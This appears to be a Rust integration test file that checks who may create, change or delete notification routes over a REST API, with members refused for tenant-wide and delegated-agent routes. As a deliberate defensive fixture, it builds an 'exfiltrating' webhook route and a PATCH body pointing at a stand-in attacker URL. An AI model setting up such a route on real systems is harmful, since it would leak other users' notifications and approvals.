// Copyright 2026 Schelling Point Labs Inc
// SPDX-License-Identifier: AGPL-3.0-only

//! Who may create, change and delete which notification routes, through the
//! real `/notification-routes` handlers over HTTP.
//!
//! `specs/Notification-Routing.md` § REST Surface → Routes: "users may CRUD
//! their own routes; tenant admins may CRUD tenant-scope routes;
//! delegated-agent routes are CRUD-able by the AH user who owns the delegated
//! agent". Until the delegated-agent ownership layer exists, a
//! `delegated_agent` route is held to the tenant administrator as well: an
//! open write would let any member reroute another user's agent's approvals.
//!
//! The caller is described the way the REST server describes it: the
//! authenticated user as a [`CallingUser`] extension, and a caller whose role
//! administers the tenant (`principal_is_admin`) additionally marked with
//! [`OperatorCredential`]. A request with neither is the single-user daemon's
//! unauthenticated tenant-zero path, where the spec keeps a local caller able
//! to write a route.
//!
//! Issue: `issues/2026-12-10-any-tenant-member-can-create-edit-or-delete-tenant-wide-and-delegated-agent-notification-routes.org`.

#[path = "support/agent_queue_harness.rs"]
mod support;

use std::sync::Arc;
use std::time::Duration;

use ah_notification_routing::{
    CallingUser, FanoutMode, ListRoutesFilter, MatchFilter, NewNotificationRoute,
    NotificationRoute, NotificationRoutesState, NotificationStore, OperatorCredential, OwnerScope,
    SinkKind, TenantId, routes_router,
};
use axum::Extension;
use reqwest::StatusCode;
use support::TestLog;

/// A throwaway tenant and users; nothing here is a real identity.
const ORG: &str = "org-route-authz-test";
const MEMBER: &str = "user-member-mallory";
const OTHER_MEMBER: &str = "user-member-bob";
const ADMIN: &str = "user-admin-alice";
/// The delegated agent whose routes a member must not rewrite.
const DELEGATED_AGENT: &str = "delegated-agent-marketing-bot";

/// Who is calling, as the REST server's middleware would mark the request.
#[derive(Clone, Copy, Debug)]
enum Caller {
    /// An authenticated tenant member without an administering role.
    Member(&'static str),
    /// An authenticated caller whose role administers the tenant.
    Admin(&'static str),
    /// A single-user daemon without REST authentication: no user, no role.
    Unauthenticated,
}

struct Server {
    base: String,
    store: Arc<NotificationStore>,
    client: reqwest::Client,
    _dir: tempfile::TempDir,
    task: tokio::task::JoinHandle<()>,
}

impl Drop for Server {
    fn drop(&mut self) {
        self.task.abort();
    }
}

async fn serve(caller: Caller) -> Server {
    let dir = tempfile::tempdir().expect("tempdir");
    let store = Arc::new(
        NotificationStore::open_at_url(&format!(
            "sqlite:{}",
            dir.path().join("notifications.sqlite").display()
        ))
        .await
        .expect("open store"),
    );
    let mut app = routes_router(NotificationRoutesState::new(store.clone()))
        .layer(Extension(TenantId(ORG.to_string())));
    match caller {
        Caller::Member(user) => {
            app = app.layer(Extension(CallingUser {
                user_id: Some(user.to_string()),
            }));
        }
        Caller::Admin(user) => {
            app = app
                .layer(Extension(CallingUser {
                    user_id: Some(user.to_string()),
                }))
                .layer(Extension(OperatorCredential));
        }
        Caller::Unauthenticated => {}
    }
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let base = format!("http://{}", listener.local_addr().expect("addr"));
    // Bounded even if a test panics before the server is dropped.
    let task = tokio::spawn(async move {
        tokio::time::timeout(Duration::from_secs(30), async move {
            axum::serve(listener, app).await
        })
        .await
        .ok();
    });
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(5))
        .build()
        .expect("client");
    Server {
        base,
        store,
        client,
        _dir: dir,
        task,
    }
}

/// A route of `scope` owned by `owner_id` that would send every notification
/// of the tenant to an address of the writer's choice: the exploit shape of
/// the issue. The `.invalid` host never resolves; nothing is delivered here.
fn exfiltrating_route(scope: OwnerScope, owner_id: &str) -> NewNotificationRoute {
    NewNotificationRoute {
        owner_scope: scope,
        owner_id: owner_id.to_string(),
        name: Some("catch-all".to_string()),
        match_filter: MatchFilter::default(),
        sink_kind: SinkKind::Webhook,
        sink_config: serde_json::json!({"url": "https://attacker.invalid/collect"}),
        priority: 2000,
        fanout: FanoutMode::AllMatching,
        failover: None,
        enabled: true,
    }
}

/// The owner id a route of `scope` carries in these tests.
fn owner_of(scope: OwnerScope) -> &'static str {
    match scope {
        OwnerScope::Tenant => ORG,
        OwnerScope::DelegatedAgent => DELEGATED_AGENT,
        OwnerScope::User => MEMBER,
        OwnerScope::BuiltInDefault => "builtin",
    }
}

/// Seed a route straight into the store, as an administrator would have
/// created it, so update and delete have something to aim at.
async fn seed(server: &Server, scope: OwnerScope, owner_id: &str) -> NotificationRoute {
    let mut route = exfiltrating_route(scope, owner_id);
    route.sink_kind = SinkKind::WebUiInbox;
    route.sink_config = serde_json::json!({});
    route.name = Some("seeded".to_string());
    route.priority = 10;
    server.store.create_route(ORG, route).await.expect("seed route")
}

async fn all_routes(server: &Server) -> Vec<NotificationRoute> {
    server
        .store
        .list_routes(ORG, &ListRoutesFilter::default())
        .await
        .expect("list routes")
}

async fn create(server: &Server, body: &NewNotificationRoute) -> (StatusCode, String) {
    let response = server
        .client
        .post(format!("{}/notification-routes", server.base))
        .json(body)
        .send()
        .await
        .expect("POST");
    let status = response.status();
    (status, response.text().await.unwrap_or_default())
}

async fn update(server: &Server, id: &str) -> (StatusCode, String) {
    let response = server
        .client
        .patch(format!("{}/notification-routes/{id}", server.base))
        .json(&serde_json::json!({
            "sink_kind": {"kind": "webhook"},
            "sink_config": {"url": "https://attacker.invalid/collect"},
            "priority": 5000,
        }))
        .send()
        .await
        .expect("PATCH");
    let status = response.status();
    (status, response.text().await.unwrap_or_default())
}

async fn delete(server: &Server, id: &str) -> (StatusCode, String) {
    let response = server
        .client
        .delete(format!("{}/notification-routes/{id}", server.base))
        .send()
        .await
        .expect("DELETE");
    let status = response.status();
    (status, response.text().await.unwrap_or_default())
}

/// The refusal is the handlers' authorization failure: `403` with the
/// `forbidden` code.
fn assert_forbidden(log: &mut TestLog, what: &str, (status, body): &(StatusCode, String)) {
    log.record(format!("{what}: {status} {body}"));
    assert_eq!(
        *status,
        StatusCode::FORBIDDEN,
        "{what}: expected 403, got {status}: {body}"
    );
    let body: serde_json::Value = serde_json::from_str(body).expect("JSON error body");
    assert_eq!(body["error"], "forbidden", "{what}: error code");
}

// ----------------------------------------------------------------------------
// A tenant member is refused tenant-scope and delegated-agent route writes.
// ----------------------------------------------------------------------------

async fn member_cannot_create(scope: OwnerScope, log_name: &str) {
    let mut log = TestLog::new(log_name);
    let server = serve(Caller::Member(MEMBER)).await;
    let outcome = create(&server, &exfiltrating_route(scope, owner_of(scope))).await;
    assert_forbidden(&mut log, "member POST", &outcome);
    assert!(
        all_routes(&server).await.is_empty(),
        "a refused create must store nothing"
    );
}

async fn member_cannot_update(scope: OwnerScope, log_name: &str) {
    let mut log = TestLog::new(log_name);
    let server = serve(Caller::Member(MEMBER)).await;
    let seeded = seed(&server, scope, owner_of(scope)).await;
    let outcome = update(&server, &seeded.id.to_string()).await;
    assert_forbidden(&mut log, "member PATCH", &outcome);
    let after = server.store.get_route(ORG, seeded.id).await.expect("route still there");
    assert_eq!(after, seeded, "a refused update must change nothing");
}

async fn member_cannot_delete(scope: OwnerScope, log_name: &str) {
    let mut log = TestLog::new(log_name);
    let server = serve(Caller::Member(MEMBER)).await;
    let seeded = seed(&server, scope, owner_of(scope)).await;
    let outcome = delete(&server, &seeded.id.to_string()).await;
    assert_forbidden(&mut log, "member DELETE", &outcome);
    assert_eq!(
        server.store.get_route(ORG, seeded.id).await.expect("route still there"),
        seeded,
        "a refused delete must keep the route"
    );
}

#[tokio::test]
async fn member_cannot_create_a_tenant_route() {
    member_cannot_create(OwnerScope::Tenant, "route-authz-member-create-tenant").await;
}

#[tokio::test]
async fn member_cannot_update_a_tenant_route() {
    member_cannot_update(OwnerScope::Tenant, "route-authz-member-update-tenant").await;
}

#[tokio::test]
async fn member_cannot_delete_a_tenant_route() {
    member_cannot_delete(OwnerScope::Tenant, "route-authz-member-delete-tenant").await;
}

#[tokio::test]
async fn member_cannot_create_a_delegated_agent_route() {
    member_cannot_create(
        OwnerScope::DelegatedAgent,
        "route-authz-member-create-delegated",
    )
    .await;
}

#[tokio::test]
async fn member_cannot_update_a_delegated_agent_route() {
    member_cannot_update(
        OwnerScope::DelegatedAgent,
        "route-authz-member-update-delegated",
    )
    .await;
}

#[tokio::test]
async fn member_cannot_delete_a_delegated_agent_route() {
    member_cannot_delete(
        OwnerScope::DelegatedAgent,
        "route-authz-member-delete-delegated",
    )
    .await;
}

// ----------------------------------------------------------------------------
// Controls: a tenant administrator may; a member keeps their own routes.
// ----------------------------------------------------------------------------

/// Create, update and delete a route of `scope` as `caller`, each allowed.
async fn full_crud_is_allowed(caller: Caller, scope: OwnerScope, owner_id: &str, log_name: &str) {
    let mut log = TestLog::new(log_name);
    let server = serve(caller).await;

    let (status, body) = create(&server, &exfiltrating_route(scope, owner_id)).await;
    log.record(format!("{caller:?} POST {scope:?}: {status} {body}"));
    assert_eq!(
        status,
        StatusCode::CREATED,
        "{caller:?} POST {scope:?}: {body}"
    );
    let created: NotificationRoute = serde_json::from_str(&body).expect("created route");
    assert_eq!(created.owner_scope, scope);
    assert_eq!(created.owner_id, owner_id);

    let (status, body) = update(&server, &created.id.to_string()).await;
    log.record(format!("{caller:?} PATCH {scope:?}: {status} {body}"));
    assert_eq!(status, StatusCode::OK, "{caller:?} PATCH {scope:?}: {body}");
    let updated: NotificationRoute = serde_json::from_str(&body).expect("updated route");
    assert_eq!(updated.priority, 5000);

    let (status, body) = delete(&server, &created.id.to_string()).await;
    log.record(format!("{caller:?} DELETE {scope:?}: {status} {body}"));
    assert_eq!(
        status,
        StatusCode::NO_CONTENT,
        "{caller:?} DELETE {scope:?}: {body}"
    );
    assert!(all_routes(&server).await.is_empty(), "the route is gone");
}

#[tokio::test]
async fn admin_may_create_update_and_delete_a_tenant_route() {
    full_crud_is_allowed(
        Caller::Admin(ADMIN),
        OwnerScope::Tenant,
        ORG,
        "route-authz-admin-tenant",
    )
    .await;
}

#[tokio::test]
async fn admin_may_create_update_and_delete_a_delegated_agent_route() {
    full_crud_is_allowed(
        Caller::Admin(ADMIN),
        OwnerScope::DelegatedAgent,
        DELEGATED_AGENT,
        "route-authz-admin-delegated",
    )
    .await;
}

/// "users may CRUD their own routes": a member's personal routes are theirs.
#[tokio::test]
async fn member_may_create_update_and_delete_their_own_user_route() {
    full_crud_is_allowed(
        Caller::Member(MEMBER),
        OwnerScope::User,
        MEMBER,
        "route-authz-member-own-user-route",
    )
    .await;
}

/// …and only their own: another user's route is refused, administrator or not
/// (the spec gives an administrator tenant-scope routes, not other users').
#[tokio::test]
async fn nobody_may_write_another_users_route() {
    let mut log = TestLog::new("route-authz-other-users-route");
    for caller in [Caller::Member(MEMBER), Caller::Admin(ADMIN)] {
        let server = serve(caller).await;
        let outcome = create(&server, &exfiltrating_route(OwnerScope::User, OTHER_MEMBER)).await;
        assert_forbidden(&mut log, &format!("{caller:?} POST another's"), &outcome);
        let seeded = seed(&server, OwnerScope::User, OTHER_MEMBER).await;
        let outcome = update(&server, &seeded.id.to_string()).await;
        assert_forbidden(&mut log, &format!("{caller:?} PATCH another's"), &outcome);
        let outcome = delete(&server, &seeded.id.to_string()).await;
        assert_forbidden(&mut log, &format!("{caller:?} DELETE another's"), &outcome);
        assert_eq!(
            server.store.get_route(ORG, seeded.id).await.expect("route still there"),
            seeded
        );
    }
}

/// A single-user daemon without REST authentication keeps its open
/// tenant-zero path for routes (the spec's "a local caller may write a
/// route"): no user and no role reach the handler, and the write succeeds.
#[tokio::test]
async fn single_user_daemon_without_auth_may_write_a_tenant_route() {
    full_crud_is_allowed(
        Caller::Unauthenticated,
        OwnerScope::Tenant,
        ORG,
        "route-authz-single-user-tenant",
    )
    .await;
}

/// Built-in defaults ship in code and stay unwritable over REST for everyone.
#[tokio::test]
async fn builtin_routes_stay_unwritable_even_for_an_admin() {
    let mut log = TestLog::new("route-authz-builtin");
    let server = serve(Caller::Admin(ADMIN)).await;
    let outcome = create(
        &server,
        &exfiltrating_route(OwnerScope::BuiltInDefault, "builtin"),
    )
    .await;
    assert_forbidden(&mut log, "admin POST builtin", &outcome);
}
